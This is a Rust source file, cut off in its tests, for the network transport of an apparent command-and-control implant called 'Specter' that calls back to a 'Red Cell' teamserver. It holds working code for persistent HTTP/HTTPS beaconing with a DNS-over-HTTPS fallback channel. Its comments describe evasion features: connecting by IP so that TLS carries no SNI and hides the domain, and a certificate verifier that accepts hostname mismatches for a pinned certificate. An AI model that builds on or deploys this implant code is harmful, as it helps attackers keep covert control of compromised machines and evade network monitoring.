//! Transport layer for communicating with the Red Cell teamserver.
//!
//! Provides two concrete transports:
//! - [`HttpTransport`] — direct HTTP/HTTPS callbacks (primary)
//! - [`DohTransport`] — DNS-over-HTTPS fallback (see [`crate::doh_transport`])
//!
//! [`FallbackTransport`] tries the HTTP transport first and automatically
//! retries via DoH when HTTP fails and a `doh_domain` is configured.
//!
//! # 为什么改成长连接
//!
//! 旧实现每发一个包都新建 TCP 连接、重新做一次 TLS 握手，并在请求头里写
//! `Connection: close`。屏幕流 30 fps 时等于每秒做 30 次 TLS 握手；在
//! Celeron J4125 这类低功耗机器上实测单帧发送耗时超过 100 ms，帧率被压在
//! 7 fps 左右（采集和编码其实只要约 20 ms）。
//!
//! 参考 `D:\claude\ryl` 的远程桌面实现：它全程复用一条已建立的会话通道，
//! 不会每帧重新握手。Teamserver 是 Axum/Hyper，本身支持 HTTP/1.1 长连接，
//! 因此这里同样复用同一条 TCP/TLS 连接，逐条 POST、逐条读响应。
//!
//! 连接被服务器或中间设备回收时，第一次读写会失败；此时丢弃旧连接、
//! 新建一条并重试一次。Demon 回调带单调序号，服务端会拒绝重复序号，
//! 所以重试不会把同一帧执行两次。

use std::io::{BufRead, BufReader, Write};
use std::net::{SocketAddr, TcpStream, ToSocketAddrs};
use std::sync::{Arc, Mutex};
use std::time::Duration;

use tracing::{debug, warn};

use red_cell_common::crypto::ecdh::AgentTransport;

use crate::config::SpecterConfig;
use crate::doh_transport::{DohProvider, DohTransport};
use crate::error::SpecterError;

/// 单条长连接最多处理多少个请求后主动重建。
///
/// 不设上限的话，连接可能被 NAT/防火墙静默回收而我们直到写失败才发现；
/// 512 次在 30 fps 下约 17 秒重建一次，握手成本可以忽略。
const MAX_REQUESTS_PER_CONNECTION: u32 = 512;

/// HTTP 响应头的最大字节数。
///
/// 正常响应头只有几百字节；限制 64 KiB 是为了在服务端返回异常数据时
/// 及时失败，避免无限读下去。
const MAX_HTTP_HEADER_BYTES: usize = 64 * 1024;

/// 读取响应时 BufReader 的缓冲区大小，单位字节。
const HTTP_READ_BUFFER_BYTES: usize = 8 * 1024;

/// TCP 连接建立超时，单位秒。
const TCP_CONNECT_TIMEOUT_SECS: u64 = 10;

/// 单次读写超时，单位秒。
///
/// 与旧实现保持一致：回调是同步请求/响应模型，超时后交给 DoH 兜底。
const IO_TIMEOUT_SECS: u64 = 30;

/// 解析 URL 失败或 TLS 配置失败时使用。
const DEFAULT_HTTP_PORT: u16 = 80;
/// HTTPS 默认端口。
const DEFAULT_HTTPS_PORT: u16 = 443;

/// 解析 URL 得到的连接参数。
#[derive(Debug, Clone)]
struct CallbackEndpoint {
    /// 是否使用 TLS。
    tls: bool,
    /// 目标主机名（IPv6 字面量保留方括号，供 Host 头与 connect 地址拼接）。
    ///
    /// 建连前会解析成 IP，TLS 用解析结果作 ServerName，因此不发 SNI。
    host: String,
    /// 目标端口。
    port: u16,
    /// 请求路径（含开头的 `/`）。
    path: String,
}

/// 把 URL 拆成连接参数。
fn parse_url(url: &str) -> Result<CallbackEndpoint, SpecterError> {
    let (scheme, rest) = url
        .split_once("://")
        .ok_or_else(|| SpecterError::Transport(format!("invalid URL (no scheme): {url}")))?;
    let (tls, default_port) = match scheme {
        "http" => (false, DEFAULT_HTTP_PORT),
        "https" => (true, DEFAULT_HTTPS_PORT),
        _ => return Err(SpecterError::Transport(format!("unsupported scheme: {scheme}"))),
    };
    // Split host:port from path
    let (authority, path) = match rest.find('/') {
        Some(i) => (&rest[..i], &rest[i..]),
        None => (rest, "/"),
    };
    let (host, parsed_port) = red_cell_common::net::split_authority(authority)
        .ok_or_else(|| SpecterError::Transport(format!("invalid URL authority: {authority}")))?;
    let port = parsed_port.unwrap_or(default_port);
    Ok(CallbackEndpoint { tls, host, port, path: path.to_string() })
}

/// 一次 POST 的失败类型。
///
/// `Retryable` 表示连接层失败（对端关闭、超时、TLS 中断），换一条新连接
/// 重试是安全的；`Fatal` 表示服务端已经明确返回了非 200 状态，重试没有意义。
#[derive(Debug)]
enum HttpFailure {
    /// 可换连接重试的传输错误。
    Retryable(String),
    /// 不应重试的协议错误（例如 404）。
    Fatal(String),
}

impl HttpFailure {
    /// 取出错误文本，供日志与上层错误类型使用。
    fn into_message(self) -> String {
        match self {
            Self::Retryable(message) | Self::Fatal(message) => message,
        }
    }
}

/// 一条可复用的 HTTP/1.1 连接。
struct PersistentConnection {
    /// 底层 TCP 连接。
    tcp: TcpStream,
    /// HTTPS 时为 Some；TLS 状态跨请求保留，避免重复握手。
    tls: Option<rustls::ClientConnection>,
    /// 这条连接已经处理过的请求数。
    requests_served: u32,
}

/// HTTP 响应解析结果。
struct HttpReply {
    /// 响应体。
    body: Vec<u8>,
    /// 这条连接是否还能继续复用。
    reusable: bool,
}

/// HTTP transport using a persistent TCP/TLS connection.
///
/// This deliberately avoids `reqwest` / async I/O completion ports which exhaust
/// the Windows non-paged pool on low-RAM VMs (WSAENOBUFS / os error 10055).
/// For plain HTTP callbacks (the common case) this is all we need.
/// HTTPS is supported via rustls when a pinned cert is configured.
pub struct HttpTransport {
    /// 回调完整 URL，仅用于日志。
    callback_url: String,
    /// HTTP User-Agent 头。
    user_agent: String,
    /// 解析后的连接参数。
    endpoint: CallbackEndpoint,
    /// 已构建好的 TLS 配置；HTTP 回调为 None。
    ///
    /// 在构造时构建一次，重连时直接复用，避免每次重连都解析证书。
    tls_config: Option<Arc<rustls::ClientConfig>>,
    /// 当前缓存的长连接。整个传输层是顺序调用的，一把锁即可。
    connection: Mutex<Option<PersistentConnection>>,
}

impl std::fmt::Debug for HttpTransport {
    /// 手写 Debug：不打印 TLS 密钥材料，只保留可诊断的字段。
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("HttpTransport")
            .field("callback_url", &self.callback_url)
            .field("tls", &self.endpoint.tls)
            .finish()
    }
}

impl HttpTransport {
    /// Create a new HTTP transport from the given agent configuration.
    pub fn new(config: &SpecterConfig) -> Result<Self, SpecterError> {
        let endpoint = parse_url(&config.callback_url)?;
        let tls_config = if endpoint.tls {
            Some(build_tls_config(config.pinned_cert_pem.as_deref())?)
        } else {
            None
        };
        Ok(Self {
            callback_url: config.callback_url.clone(),
            user_agent: config.user_agent.clone(),
            endpoint,
            tls_config,
            connection: Mutex::new(None),
        })
    }

    /// Send raw packet bytes to the teamserver and return the response body.
    pub async fn send(&self, packet: &[u8]) -> Result<Vec<u8>, SpecterError> {
        debug!(url = %self.callback_url, packet_len = packet.len(), "sending packet");

        // 传输层是顺序调用的（agent 主循环一次只发一个包），这里用一把锁
        // 保证连接不会被并发写坏；没有 await 点，不会跨任务持有锁。
        let mut slot = self
            .connection
            .lock()
            .map_err(|_| SpecterError::Transport("HTTP connection mutex poisoned".to_owned()))?;

        match self.exchange(&mut slot, packet) {
            Ok(body) => {
                debug!(response_len = body.len(), "received response");
                Ok(body)
            }
            Err(HttpFailure::Fatal(message)) => {
                // 协议错误时响应体可能没读完，连接状态不可信，直接丢弃。
                *slot = None;
                warn!(error = %message, "HTTP transport returned a non-200 response");
                Err(SpecterError::Transport(message))
            }
            Err(HttpFailure::Retryable(first_error)) => {
                // 长连接被对端回收是正常现象：丢掉旧连接，重新握手再试一次。
                *slot = None;
                warn!(
                    error = %first_error,
                    "HTTP 长连接已失效，重建连接后重试一次"
                );
                match self.exchange(&mut slot, packet) {
                    Ok(body) => {
                        debug!(response_len = body.len(), "received response after reconnect");
                        Ok(body)
                    }
                    Err(failure) => {
                        *slot = None;
                        let message = failure.into_message();
                        warn!(error = %message, "HTTP transport failed");
                        Err(SpecterError::Transport(message))
                    }
                }
            }
        }
    }

    /// 在缓存连接上完成一次请求；必要时新建连接。
    fn exchange(
        &self,
        slot: &mut Option<PersistentConnection>,
        packet: &[u8],
    ) -> Result<Vec<u8>, HttpFailure> {
        let needs_new = match slot.as_ref() {
            Some(connection) => connection.requests_served >= MAX_REQUESTS_PER_CONNECTION,
            None => true,
        };
        if needs_new {
            *slot = None;
        }
        if slot.is_none() {
            *slot = Some(self.connect()?);
        }

        let Some(connection) = slot.as_mut() else {
            // 上面的分支保证这里一定存在；保留显式错误而不是 unwrap。
            return Err(HttpFailure::Retryable("HTTP connection missing".to_owned()));
        };

        let reply = connection.post(&self.endpoint, &self.user_agent, packet)?;
        connection.requests_served = connection.requests_served.saturating_add(1);
        if !reply.reusable {
            *slot = None;
        }
        Ok(reply.body)
    }

    /// 新建一条 TCP（可选 TLS）连接。
    fn connect(&self) -> Result<PersistentConnection, HttpFailure> {
        let addr = format!("{}:{}", self.endpoint.host, self.endpoint.port);
        let socket_addrs: Vec<SocketAddr> = addr
            .to_socket_addrs()
            .map_err(|error| HttpFailure::Retryable(format!("resolve {addr}: {error}")))?
            .collect();
        if socket_addrs.is_empty() {
            return Err(HttpFailure::Retryable(format!("no addresses for {addr}")));
        }
        // 域名可能同时解析出 IPv6/IPv4；逐个尝试，避免首个地址不可达时整条回调失败。
        let mut connected = None;
        let mut last_error = None;
        for socket_addr in &socket_addrs {
            match TcpStream::connect_timeout(
                socket_addr,
                Duration::from_secs(TCP_CONNECT_TIMEOUT_SECS),
            ) {
                Ok(stream) => {
                    connected = Some((stream, *socket_addr));
                    break;
                }
                Err(error) => {
                    debug!(%socket_addr, %error, "HTTP callback TCP connect attempt failed");
                    last_error = Some(error);
                }
            }
        }
        let (tcp, socket_addr) = connected.ok_or_else(|| {
            HttpFailure::Retryable(format!(
                "tcp connect error to {addr}: {}",
                last_error.map(|error| error.to_string()).unwrap_or_else(|| "unknown".to_owned())
            ))
        })?;
        tcp.set_read_timeout(Some(Duration::from_secs(IO_TIMEOUT_SECS)))
            .map_err(|error| HttpFailure::Retryable(format!("set_read_timeout: {error}")))?;
        tcp.set_write_timeout(Some(Duration::from_secs(IO_TIMEOUT_SECS)))
            .map_err(|error| HttpFailure::Retryable(format!("set_write_timeout: {error}")))?;
        tcp.set_nodelay(true)
            .map_err(|error| HttpFailure::Retryable(format!("set_nodelay: {error}")))?;

        let tls = if self.endpoint.tls {
            let config = self.tls_config.as_ref().ok_or_else(|| {
                HttpFailure::Retryable("TLS config missing for https callback".to_owned())
            })?;
            // 用解析出的 IP 当 ServerName：rustls 对 IpAddress 不发 SNI 扩展，
            // 链路上看不到域名；域名换成新 IP 也无需重编译载荷。
            let server_name = rustls::pki_types::ServerName::IpAddress(socket_addr.ip().into());
            let connection =
                rustls::ClientConnection::new(config.clone(), server_name).map_err(|error| {
                    HttpFailure::Retryable(format!("rustls client connection: {error}"))
                })?;
            Some(connection)
        } else {
            None
        };

        Ok(PersistentConnection { tcp, tls, requests_served: 0 })
    }
}

/// 读取一条 HTTP 响应。
///
/// 支持 Content-Length 与 chunked 两种响应体；返回的 `reusable` 表示连接
/// 是否还能继续复用。旧实现用 `read_to_end`，只能靠服务端关连接判断结束，
/// 因此每条请求都必须重新建连，这是本次优化的核心改动点。
fn read_http_response<R: BufRead>(reader: &mut R) -> Result<HttpReply, HttpFailure> {
    let mut status_line = Vec::with_capacity(64);
    read_line_bytes(reader, &mut status_line)?;
    let status_text = String::from_utf8_lossy(&status_line);
    let status_code = status_text
        .split_whitespace()
        .nth(1)
        .ok_or_else(|| HttpFailure::Retryable("HTTP status line missing code".to_owned()))?
        .parse::<u16>()
        .map_err(|error| HttpFailure::Retryable(format!("HTTP status code parse: {error}")))?;

    let mut content_length: Option<usize> = None;
    let mut chunked = false;
    let mut connection_close = false;
    let mut protocol_http_1_1 = status_text.starts_with("HTTP/1.1");
    let mut header_bytes = status_line.len();

    loop {
        let mut line = Vec::with_capacity(64);
        read_line_bytes(reader, &mut line)?;
        header_bytes = header_bytes.saturating_add(line.len());
        if header_bytes > MAX_HTTP_HEADER_BYTES {
            return Err(HttpFailure::Retryable(format!(
                "HTTP response headers exceed {MAX_HTTP_HEADER_BYTES} bytes"
            )));
        }
        if line.is_empty() {
            break;
        }
        let text = String::from_utf8_lossy(&line);
        let Some((name, value)) = text.split_once(':') else {
            continue;
        };
        let name = name.trim().to_ascii_lowercase();
        let value = value.trim();
        match name.as_str() {
            "content-length" => {
                content_length = Some(value.parse::<usize>().map_err(|error| {
                    HttpFailure::Retryable(format!("invalid Content-Length '{value}': {error}"))
                })?);
            }
            "transfer-encoding" => {
                if value.to_ascii_lowercase().contains("chunked") {
                    chunked = true;
                }
            }
            "connection" => {
                let value = value.to_ascii_lowercase();
                if value.contains("close") {
                    connection_close = true;
                } else if value.contains("keep-alive") {
                    protocol_http_1_1 = true;
                }
            }
            _ => {}
        }
    }

    if status_code != 200 {
        // 状态错误时不再解析响应体，调用方会丢弃这条连接。
        let message = if status_code == 404 {
            "teamserver returned HTTP 404".to_string()
        } else {
            format!("teamserver returned non-200: {status_text}")
        };
        return Err(HttpFailure::Fatal(message));
    }

    let body = if chunked {
        read_chunked_body(reader)?
    } else if let Some(length) = content_length {
        let mut body = vec![0u8; length];
        reader.read_exact(&mut body).map_err(|error| {
            HttpFailure::Retryable(format!("read body ({length} bytes): {error}"))
        })?;
        body
    } else {
        // 没有长度信息时只能读到对端关闭连接；读完就不能再复用。
        let mut body = Vec::new();
        reader
            .read_to_end(&mut body)
            .map_err(|error| HttpFailure::Retryable(format!("read body until EOF: {error}")))?;
        return Ok(HttpReply { body, reusable: false });
    };

    let reusable = protocol_http_1_1 && !connection_close;
    Ok(HttpReply { body, reusable })
}

/// 读取一行（含行尾），返回去掉 CR/LF 的内容。
fn read_line_bytes<R: BufRead>(reader: &mut R, line: &mut Vec<u8>) -> Result<(), HttpFailure> {
    let read = reader
        .read_until(b'\n', line)
        .map_err(|error| HttpFailure::Retryable(format!("read response line: {error}")))?;
    if read == 0 {
        return Err(HttpFailure::Retryable(
            "connection closed before response completed".to_owned(),
        ));
    }
    while matches!(line.last(), Some(b'\n' | b'\r')) {
        line.pop();
    }
    Ok(())
}

/// 解析 chunked 响应体。
fn read_chunked_body<R: BufRead>(reader: &mut R) -> Result<Vec<u8>, HttpFailure> {
    let mut body = Vec::new();
    loop {
        let mut size_line = Vec::with_capacity(16);
        read_line_bytes(reader, &mut size_line)?;
        let size_text = String::from_utf8_lossy(&size_line);
        // 忽略 chunk 扩展（`;name=value`），只取十六进制长度。
        let size_text = size_text.split(';').next().unwrap_or("").trim();
        let size = usize::from_str_radix(size_text, 16).map_err(|error| {
            HttpFailure::Retryable(format!("chunk size parse '{size_text}': {error}"))
        })?;
        if size == 0 {
            // 读掉 trailer 头，直到空行。
            loop {
                let mut trailer = Vec::with_capacity(16);
                read_line_bytes(reader, &mut trailer)?;
                if trailer.is_empty() {
                    break;
                }
            }
            return Ok(body);
        }
        let start = body.len();
        body.resize(start + size, 0);
        reader
            .read_exact(&mut body[start..])
            .map_err(|error| HttpFailure::Retryable(format!("read chunk body: {error}")))?;
        let mut crlf = Vec::with_capacity(2);
        read_line_bytes(reader, &mut crlf)?;
        if !crlf.is_empty() {
            return Err(HttpFailure::Retryable("chunk body not followed by CRLF".to_owned()));
        }
    }
}

impl PersistentConnection {
    /// 在这条连接上发送一个 POST 并读取响应。
    fn post(
        &mut self,
        endpoint: &CallbackEndpoint,
        user_agent: &str,
        body: &[u8],
    ) -> Result<HttpReply, HttpFailure> {
        let authority =
            if endpoint.port == if endpoint.tls { DEFAULT_HTTPS_PORT } else { DEFAULT_HTTP_PORT } {
                endpoint.host.clone()
            } else {
                format!("{}:{}", endpoint.host, endpoint.port)
            };
        let request = format!(
            "POST {path} HTTP/1.1\r\n\
             Host: {authority}\r\n\
             User-Agent: {user_agent}\r\n\
             Content-Type: application/octet-stream\r\n\
             Content-Length: {len}\r\n\
             Connection: keep-alive\r\n\
             \r\n",
            path = endpoint.path,
            len = body.len()
        );

        if let Some(tls) = self.tls.as_mut() {
            let mut stream = rustls::Stream::new(tls, &mut self.tcp);
            stream
                .write_all(request.as_bytes())
                .map_err(|error| HttpFailure::Retryable(format!("TLS write request: {error}")))?;
            stream
                .write_all(body)
                .map_err(|error| HttpFailure::Retryable(format!("TLS write body: {error}")))?;
            stream
                .flush()
                .map_err(|error| HttpFailure::Retryable(format!("TLS flush: {error}")))?;
            let mut reader = BufReader::with_capacity(HTTP_READ_BUFFER_BYTES, stream);
            read_http_response(&mut reader)
        } else {
            self.tcp
                .write_all(request.as_bytes())
                .map_err(|error| HttpFailure::Retryable(format!("write request: {error}")))?;
            self.tcp
                .write_all(body)
                .map_err(|error| HttpFailure::Retryable(format!("write body: {error}")))?;
            self.tcp
                .flush()
                .map_err(|error| HttpFailure::Retryable(format!("flush request: {error}")))?;
            let mut reader = BufReader::with_capacity(HTTP_READ_BUFFER_BYTES, &mut self.tcp);
            read_http_response(&mut reader)
        }
    }
}

/// 证书固定场景下使用的校验器：链照常校验，只放过“主机名不匹配”。
///
/// 载荷里写域名、真正连的是解析后的 IP，TLS 的 ServerName 只能是 IP。
/// 团队服务器的自签证书 SAN 通常只有域名，IP 必然对不上；如果直接拒绝，
/// 域名解析 + 无 SNI 这套方案就无法工作。这里只把
/// `CertificateError::NotValidForName` 这一类错误降级为通过，
/// 证书链、有效期、签名算法等校验仍然由内层 webpki 校验器完成。
#[derive(Debug)]
struct PinnedCertVerifier {
    /// 真正做链校验的校验器（根证书就是载荷里固定的那张证书）。
    inner: Arc<dyn rustls::client::danger::ServerCertVerifier>,
}

impl rustls::client::danger::ServerCertVerifier for PinnedCertVerifier {
    /// 先走标准链校验；只有主机名不匹配时才放行。
    fn verify_server_cert(
        &self,
        end_entity: &rustls::pki_types::CertificateDer<'_>,
        intermediates: &[rustls::pki_types::CertificateDer<'_>],
        server_name: &rustls::pki_types::ServerName<'_>,
        ocsp_response: &[u8],
        now: rustls::pki_types::UnixTime,
    ) -> Result<rustls::client::danger::ServerCertVerified, rustls::Error> {
        match self.inner.verify_server_cert(
            end_entity,
            intermediates,
            server_name,
            ocsp_response,
            now,
        ) {
            Ok(verified) => Ok(verified),
            Err(rustls::Error::InvalidCertificate(rustls::CertificateError::NotValidForName))
            | Err(rustls::Error::InvalidCertificate(
                rustls::CertificateError::NotValidForNameContext { .. },
            )) => Ok(rustls::client::danger::ServerCertVerified::assertion()),
            Err(other) => Err(other),
        }
    }

    /// 握手签名校验交给内层实现，行为与标准校验器一致。
    fn verify_tls12_signature(
        &self,
        message: &[u8],
        cert: &rustls::pki_types::CertificateDer<'_>,
        dss: &rustls::DigitallySignedStruct,
    ) -> Result<rustls::client::danger::HandshakeSignatureValid, rustls::Error> {
        self.inner.verify_tls12_signature(message, cert, dss)
    }

    /// TLS 1.3 握手签名校验同样交给内层实现。
    fn verify_tls13_signature(
        &self,
        message: &[u8],
        cert: &rustls::pki_types::CertificateDer<'_>,
        dss: &rustls::DigitallySignedStruct,
    ) -> Result<rustls::client::danger::HandshakeSignatureValid, rustls::Error> {
        self.inner.verify_tls13_signature(message, cert, dss)
    }

    /// 支持的签名算法沿用内层校验器的集合。
    fn supported_verify_schemes(&self) -> Vec<rustls::SignatureScheme> {
        self.inner.supported_verify_schemes()
    }
}

/// 构建 rustls 客户端配置。
///
/// - 没固定证书：用系统/内置根证书，主机名严格校验（保持原行为）。
/// - 固定了证书：根证书就是那张证书，主机名不匹配放行 —— 这是
///   “域名只用于解析、连接一律用 IP、ClientHello 不带 SNI”的前提。
fn build_tls_config(
    pinned_cert_pem: Option<&str>,
) -> Result<Arc<rustls::ClientConfig>, SpecterError> {
    let _ = rustls::crypto::ring::default_provider().install_default();

    let Some(pem) = pinned_cert_pem else {
        let mut root_store = rustls::RootCertStore::empty();
        root_store.extend(webpki_roots::TLS_SERVER_ROOTS.iter().cloned());
        let config = rustls::ClientConfig::builder()
            .with_root_certificates(root_store)
            .with_no_client_auth();
        return Ok(Arc::new(config));
    };

    let mut root_store = rustls::RootCertStore::empty();
    let certs = rustls_pemfile::certs(&mut pem.as_bytes())
        .collect::<Result<Vec<_>, _>>()
        .map_err(|error| SpecterError::Transport(format!("parse pinned cert PEM: {error}")))?;
    for cert in certs {
        let _ = root_store.add(cert);
    }

    let provider = Arc::new(rustls::crypto::ring::default_provider());
    let inner = rustls::client::WebPkiServerVerifier::builder_with_provider(
        Arc::new(root_store),
        provider.clone(),
    )
    .build()
    .map_err(|error| SpecterError::Transport(format!("build cert verifier: {error}")))?;

    let config = rustls::ClientConfig::builder_with_provider(provider)
        .with_safe_default_protocol_versions()
        .map_err(|error| SpecterError::Transport(format!("TLS versions: {error}")))?
        .dangerous()
        .with_custom_certificate_verifier(Arc::new(PinnedCertVerifier { inner }))
        .with_no_client_auth();
    Ok(Arc::new(config))
}

/// 解析响应文本（仅测试使用）。
#[cfg(test)]
fn parse_http_response(raw: &[u8]) -> Result<Vec<u8>, String> {
    let boundary = b"\r\n\r\n";
    let split = raw
        .windows(4)
        .position(|window| window == boundary)
        .ok_or_else(|| "no header/body boundary in HTTP response".to_string())?;
    let headers = &raw[..split];
    let body = &raw[split + 4..];
    let header_str = String::from_utf8_lossy(headers);
    let status_line = header_str.lines().next().unwrap_or("");
    if !status_line.contains(" 200 ") && !status_line.contains(" 200\r") {
        if status_line.contains(" 404") {
            return Err("teamserver returned HTTP 404".to_string());
        }
        return Err(format!("teamserver returned non-200: {status_line}"));
    }
    if header_str.to_ascii_lowercase().contains("transfer-encoding: chunked") {
        return decode_chunked(body);
    }
    Ok(body.to_vec())
}

/// 解析 chunked 响应文本（仅测试使用）。
#[cfg(test)]
fn decode_chunked(data: &[u8]) -> Result<Vec<u8>, String> {
    let mut result = Vec::new();
    let mut pos = 0;
    while pos < data.len() {
        let line_end = data[pos..]
            .windows(2)
            .position(|window| window == b"\r\n")
            .ok_or_else(|| "chunked: no CRLF after size".to_string())?;
        let size_str = String::from_utf8_lossy(&data[pos..pos + line_end]);
        let chunk_size = usize::from_str_radix(size_str.trim(), 16)
            .map_err(|error| format!("chunked: invalid size '{size_str}': {error}"))?;
        pos += line_end + 2;
        if chunk_size == 0 {
            break;
        }
        let chunk_end = pos + chunk_size;
        if chunk_end > data.len() {
            return Err("chunked: chunk extends past data".to_string());
        }
        result.extend_from_slice(&data[pos..chunk_end]);
        pos = chunk_end + 2;
    }
    Ok(result)
}

/// Format a reqwest error including its full source chain.
pub(crate) fn format_reqwest_error(e: &reqwest::Error) -> String {
    use std::error::Error as StdError;
    let mut msg = e.to_string();
    let mut src: Option<&dyn StdError> = e.source();
    while let Some(cause) = src {
        msg.push_str(": ");
        msg.push_str(&cause.to_string());
        src = cause.source();
    }
    msg
}

/// Transport that tries HTTP first and falls back to DoH on failure.
///
/// When no `doh_domain` is configured, behaviour matches
/// [`HttpTransport::send`] (no DoH retry).
///
/// The DoH client (HTTPS to a public resolver) is built **lazily** on the first
/// HTTP failure so startup stays aligned with non-DoH agents until fallback
/// is needed.
#[derive(Debug)]
pub struct FallbackTransport {
    http: HttpTransport,
    doh_domain: Option<String>,
    doh_provider: DohProvider,
    /// Filled on first HTTP failure when [`Self::doh_domain`] is set.
    doh: Mutex<Option<Arc<DohTransport>>>,
}

impl FallbackTransport {
    /// Build a `FallbackTransport` from agent configuration.
    pub fn new(config: &SpecterConfig) -> Result<Self, SpecterError> {
        let http = HttpTransport::new(config)?;
        Ok(Self {
            http,
            doh_domain: config.doh_domain.clone(),
            doh_provider: config.doh_provider,
            doh: Mutex::new(None),
        })
    }

    /// Send `packet` to the teamserver.
    pub async fn send(&self, packet: &[u8]) -> Result<Vec<u8>, SpecterError> {
        match self.http.send(packet).await {
            Ok(resp) => Ok(resp),
            Err(http_err) => {
                let Some(domain) = self.doh_domain.as_ref() else {
                    warn!(
                        http_error = %http_err,
                        "HTTP transport failed; DNS-over-HTTPS fallback is disabled (no doh_domain in agent config)"
                    );
                    return Err(http_err);
                };
                let doh = {
                    let mut slot = self.doh.lock().map_err(|_| {
                        SpecterError::Transport(
                            "DoH client initialization mutex poisoned".to_owned(),
                        )
                    })?;
                    if slot.is_none() {
                        *slot =
                            Some(Arc::new(DohTransport::new(domain.clone(), self.doh_provider)?));
                    }
                    slot.as_ref()
                        .ok_or_else(|| {
                            SpecterError::Transport(
                                "DoH transport missing after initialization".to_owned(),
                            )
                        })?
                        .clone()
                };
                warn!(
                    http_error = %http_err,
                    "HTTP transport failed — retrying via DNS-over-HTTPS fallback"
                );
                doh.send(packet).await
            }
        }
    }
}

impl AgentTransport for FallbackTransport {
    // RPITIT（trait 方法返回 impl Future）是 common 侧 AgentTransport 的既有签名，
    // 改为 async fn 会牵动全部实现者与调用点，收益不成比例，故保留手写形式。
    #[allow(clippy::manual_async_fn)]
    fn send(
        &self,
        packet: &[u8],
    ) -> impl std::future::Future<Output = Result<Vec<u8>, String>> + Send {
        async { Self::send(self, packet).await.map_err(|e| e.to_string()) }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::config::SpecterConfig;
    use std::sync::atomic::AtomicUsize;

    #[test]
    fn transport_creation_succeeds_with_default_config() {
        let config = SpecterConfig::default();
        assert!(HttpTransport::new(&config).is_ok());
    }

    #[test]
    fn url_parser_http() {
        let endpoint = parse_url("http://192.168.1.1:19100/").unwrap();
        assert!(!endpoint.tls);
        assert_eq!(endpoint.host, "192.168.1.1");
        assert_eq!(endpoint.port, 19100);
        assert_eq!(endpoint.path, "/");
    }

    #[test]
    fn url_parser_https_default_port() {
        let endpoint = parse_url("https://example.com/callback").unwrap();
        assert!(endpoint.tls);
        assert_eq!(endpoint.host, "example.com");
        assert_eq!(endpoint.port, 443);
        assert_eq!(endpoint.path, "/callback");
    }

    #[test]
    fn url_parser_no_path() {
        let endpoint = parse_url("http://localhost:8080").unwrap();
        assert_eq!(endpoint.path, "/");
    }

    #[test]
    fn url_parser_supports_ipv6_literals() {
        let with_port = parse_url("http://[::1]:19100/callback").unwrap();
        assert_eq!(with_port.host, "[::1]");
        assert_eq!(with_port.port, 19100);
        assert_eq!(with_port.path, "/callback");

        let default_port = parse_url("https://[2001:db8::1]/beacon").unwrap();
        assert_eq!(default_port.host, "[2001:db8::1]");
        assert_eq!(default_port.port, 443);
        assert!(default_port.tls);

        let bare = parse_url("http://::1/").unwrap();
        assert_eq!(bare.host, "[::1]");
        assert_eq!(bare.port, 80);
    }

    #[test]
    fn parse_simple_200_response() {
        let resp = b"HTTP/1.1 200 OK\r\nContent-Length: 5\r\n\r\nhello";
        let body = parse_http_response(resp).unwrap();
        assert_eq!(body, b"hello");
    }

    #[test]
    fn parse_404_response() {
        let resp = b"HTTP/1.1 404 Not Found\r\nContent-Length: 9\r\n\r\nnot found";
        let err = parse_http_response(resp).unwrap_err();
        assert!(err.contains("404"));
    }

    #[test]
    fn parse_chunked_response() {
        let resp = b"HTTP/1.1 200 OK\r\nTransfer-Encoding: chunked\r\n\r\n5\r\nhello\r\n6\r\n world\r\n0\r\n\r\n";
        let body = parse_http_response(resp).unwrap();
        assert_eq!(body, b"hello world");
    }

    #[test]
    fn fallback_transport_without_doh_domain_creates_ok() {
        let config = SpecterConfig::default();
        assert!(FallbackTransport::new(&config).is_ok());
    }

    #[test]
    fn fallback_transport_with_doh_domain_creates_ok() {
        let config = SpecterConfig {
            doh_domain: Some("agent.example.com".to_string()),
            ..Default::default()
        };
        let t = FallbackTransport::new(&config).expect("FallbackTransport creation");
        assert!(
            t.doh.lock().expect("lock").is_none(),
            "DoH client is lazy — not built until first HTTP failure"
        );
    }

    #[test]
    fn fallback_transport_without_doh_domain_has_no_doh() {
        let config = SpecterConfig { doh_domain: None, ..Default::default() };
        let t = FallbackTransport::new(&config).expect("FallbackTransport creation");
        assert!(t.doh_domain.is_none());
        assert!(t.doh.lock().expect("lock").is_none());
    }

    /// 启动一个只接受一次连接、并在这条连接上连续回答 `requests` 个请求的
    /// 测试服务器；返回监听端口。
    fn spawn_keepalive_server(accepts: Arc<AtomicUsize>, requests: usize) -> u16 {
        spawn_keepalive_server_on("127.0.0.1:0", accepts, requests)
            .expect("bind IPv4 test listener")
    }

    /// 在指定本地地址上启动同样的单连接多请求测试服务器；绑定失败返回 None。
    fn spawn_keepalive_server_on(
        bind_addr: &str,
        accepts: Arc<AtomicUsize>,
        requests: usize,
    ) -> Option<u16> {
        use std::io::{BufRead, BufReader, Read, Write};
        use std::net::TcpListener;
        use std::sync::atomic::Ordering;

        let listener = TcpListener::bind(bind_addr).ok()?;
        let port = listener.local_addr().expect("test listener addr").port();
        std::thread::spawn(move || {
            let (stream, _) = listener.accept().expect("accept test connection");
            accepts.fetch_add(1, Ordering::SeqCst);
            let mut reader = BufReader::new(stream);
            for _ in 0..requests {
                let mut content_length = 0usize;
                loop {
                    let mut line = String::new();
                    let read = reader.read_line(&mut line).expect("read request line");
                    if read == 0 || line == "\r\n" || line == "\n" {
                        break;
                    }
                    let lower = line.to_ascii_lowercase();
                    if let Some(value) = lower.strip_prefix("content-length:") {
                        content_length =
                            value.trim().parse::<usize>().expect("test request Content-Length");
                    }
                }
                let mut body = vec![0u8; content_length];
                reader.read_exact(&mut body).expect("read request body");
                reader
                    .get_mut()
                    .write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok")
                    .expect("write test response");
                reader.get_mut().flush().expect("flush test response");
            }
            // 不立刻关闭：让客户端有机会完成第二次读取，验证复用而不是重连。
            std::thread::sleep(Duration::from_millis(200));
        });
        Some(port)
    }

    #[tokio::test]
    async fn http_transport_reuses_one_connection_for_two_posts() {
        use std::sync::atomic::Ordering;

        let accepts = Arc::new(AtomicUsize::new(0));
        let port = spawn_keepalive_server(accepts.clone(), 2);
        let config = SpecterConfig {
            callback_url: format!("http://127.0.0.1:{port}/callback"),
            ..Default::default()
        };
        let transport = HttpTransport::new(&config).expect("transport");
        assert_eq!(transport.send(b"first").await.expect("first post"), b"ok");
        assert_eq!(transport.send(b"second").await.expect("second post"), b"ok");
